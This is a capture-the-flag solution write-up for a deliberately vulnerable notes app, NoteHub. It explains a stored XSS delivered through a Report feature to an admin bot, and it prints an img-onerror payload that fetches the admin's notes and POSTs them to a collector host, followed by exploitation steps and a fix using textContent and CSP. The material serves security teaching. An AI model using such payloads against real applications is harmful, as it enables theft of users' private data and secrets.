# Solution — NoteHub

**What you steal:** the admin's private `Prod secrets` note — its live DB URL,
Stripe key, and recovery code. You never log in as admin and never read `db.json`.

## TL;DR

The backend authorization is correct everywhere: `/api/notes` filters by the
session user, a `user_id` in the request body is ignored, session cookies are
`HttpOnly`, and `/api/reports` is admin-only. The one bug is in the **render
layer** — both `templates/notes.html` and `templates/inbox.html` drop
user-controlled note content into `innerHTML`. That is a **stored XSS**.

The **Report** feature delivers your note to an admin bot that logs in and opens
`/inbox`. Because the inbox renders your note via `innerHTML`, your payload runs
**in the admin's browser, in the admin's origin, with the admin's session**. You
can't read the cookie (`HttpOnly`), so the payload instead *uses* the admin's
session to fetch `/api/notes` — which, for the admin, returns the secrets note — and
forwards the response to your collector.

## The payload (store it as a note's content)

```html
<img src=x onerror="fetch('/api/notes').then(r=>r.json()).then(d=>fetch('http://127.0.0.1:8000/collect',{method:'POST',body:JSON.stringify(d)}))">
```

`<img src=x onerror=...>` fires immediately on render — no click, no user
interaction. The admin bot just has to open the inbox.

## Steps (manual)

1. `docker compose up --build` and open <http://localhost:5000>.
2. Log in as `student` / `student123`.
3. Create a note whose **content** is the payload above.
4. Click **Report** on it.
5. Watch the collector: <http://localhost:8000> (or `docker compose logs -f`).
6. The admin's notes — including the `Prod secrets` note (`user_id: 1`) — land there.

## Steps (automated)

```bash
python3 solution/solve.py            # against localhost
python3 solution/solve.py http://localhost:5000 http://localhost:8000
```

## Why this is the lesson

- **Stored note content** → persistence (the payload survives the session).
- **Unescaped `innerHTML`** → execution in the viewer's browser.
- **Report feature** → delivery: someone else becomes the viewer.
- **Admin bot** → the victim with the privilege you lack.
- **Correct backend authz** → the reason XSS is the *only* path.
- **HttpOnly cookie** → the reason it must be XSS, not cookie theft.

> An XSS is not "you running JavaScript on someone else's page."
> It is "you running JavaScript with someone else's privileges."

## The fix

Stop building DOM from strings. Use `textContent`, or escape on insertion, e.g.:

```js
const h3 = document.createElement('h3');
h3.textContent = n.title;        // not innerHTML
```

A Content-Security-Policy without `unsafe-inline` would also neutralize the
inline `onerror` handler as defense in depth.
